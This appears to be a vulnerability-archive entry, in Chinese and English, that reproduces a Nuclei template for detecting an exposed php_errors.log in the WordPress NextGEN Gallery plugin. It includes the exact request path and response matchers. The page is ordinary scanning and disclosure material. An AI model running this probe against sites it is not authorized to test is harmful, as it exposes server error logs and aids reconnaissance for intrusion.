---
title: 'wp-nextgen-gallery-log: WordPress Gallery Plugin / NextGEN Gallery (nextgen-gallery) Error Log Disclosure'
cve: ''
severity: 低危
type: ''
vendor: wordpress
product: WordPress Gallery Plugin
published: '2026-01-08'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-nextgen-gallery-log.yaml
biupoc_url: https://poc.biu.life/ti/rPTG4RufhUiNan7rSZ9Atv95NC8veUC70dZpAN_tj1P-jgi_jYkP7C6dP2N3Ja0BcfrcVs7oXxbBcKcbvpr8bi2va6fnYwBjiB4CB5mKuP3zB_eCoytTpl51wPL4vhjSHfu_9Z_dXjU
references:
- https://pentest-tools.com/vulnerabilities-exploits/wordpress-gallery-plugin-nextgen-gallery-nextgen-gallery-error-log-disclosure_28440
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-nextgen-gallery-log.yaml
- https://pentest-tools.com/vulnerabilities-exploits/wordpress-nextgen-gallery-pro-error-log-disclosure_28424
- https://s4e.io/tools/wordpress-gallery-plugin-nextgen-gallery-nextgen-gallery-error-log-disclosure-detection-scanner
- https://s4e.io/tools/wordpress-nextgen-gallery-pro-error-log-disclosure-scanner
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/20512535407
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.7
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/nextgen-gallery/wordpress-gallery-plugin-nextgen-gallery-2246-sensitive-information-disclosure
---

# wp-nextgen-gallery-log: WordPress Gallery Plugin / NextGEN Gallery (nextgen-gallery) Error Log Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/rPTG4RufhUiNan7rSZ9Atv95NC8veUC70dZpAN_tj1P-jgi_jYkP7C6dP2N3Ja0BcfrcVs7oXxbBcKcbvpr8bi2va6fnYwBjiB4CB5mKuP3zB_eCoytTpl51wPL4vhjSHfu_9Z_dXjU) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：WordPress Gallery Plugin
- **收录日期**：2026-01-08
- **PoC 状态**：Public

## 描述

The WordPress NextGEN Gallery plugin exposes a PHP error log file (php_errors.log) within its admin directory that is directly accessible without authentication.

## PoC

```yaml
id: wp-nextgen-gallery-log

info:
  name: WordPress Gallery Plugin / NextGEN Gallery (nextgen-gallery) Error Log Disclosure
  author: DhiyaneshDk
  severity: low
  description: |
    The WordPress NextGEN Gallery plugin exposes a PHP error log file (php_errors.log) within its admin directory that is directly accessible without authentication.
  reference:
    - https://wordpress.org/plugins/nextgen-gallery/
  metadata:
    verified: true
    max-requests: 1
    publicwww-query: "/wp-content/plugins/nextgen-gallery/"
  tags: debug,wordpress,wp,wp-plugin,nextgen-gallery,log,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/plugins/nextgen-gallery/admin/php_errors.log"

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains(body, "nextgen-gallery")'
          - 'contains_any(body, "PHP Warning:", "failed to open dir")'
        condition: and
# digest: 4a0a004730450220135bd5177d81722590a6dc84d4a8916ab1733dd2373ac53404ff96cac1a48b35022100b7071a990ba99a11d49c1546a7071d40810183019153b756f59684fd87c32476:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_wp-nextgen-gallery-log-wordpress-gallery-plugin-nextgen-gallery-nextgen-gallery-error-log.yaml`](../../pocs/2026/2026_wp-nextgen-gallery-log-wordpress-gallery-plugin-nextgen-gallery-nextgen-gallery-error-log.yaml)


## 参考链接

- https://pentest-tools.com/vulnerabilities-exploits/wordpress-gallery-plugin-nextgen-gallery-nextgen-gallery-error-log-disclosure_28440
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-nextgen-gallery-log.yaml
- https://pentest-tools.com/vulnerabilities-exploits/wordpress-nextgen-gallery-pro-error-log-disclosure_28424
- https://s4e.io/tools/wordpress-gallery-plugin-nextgen-gallery-nextgen-gallery-error-log-disclosure-detection-scanner
- https://s4e.io/tools/wordpress-nextgen-gallery-pro-error-log-disclosure-scanner
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/20512535407
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.7
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/nextgen-gallery/wordpress-gallery-plugin-nextgen-gallery-2246-sensitive-information-disclosure
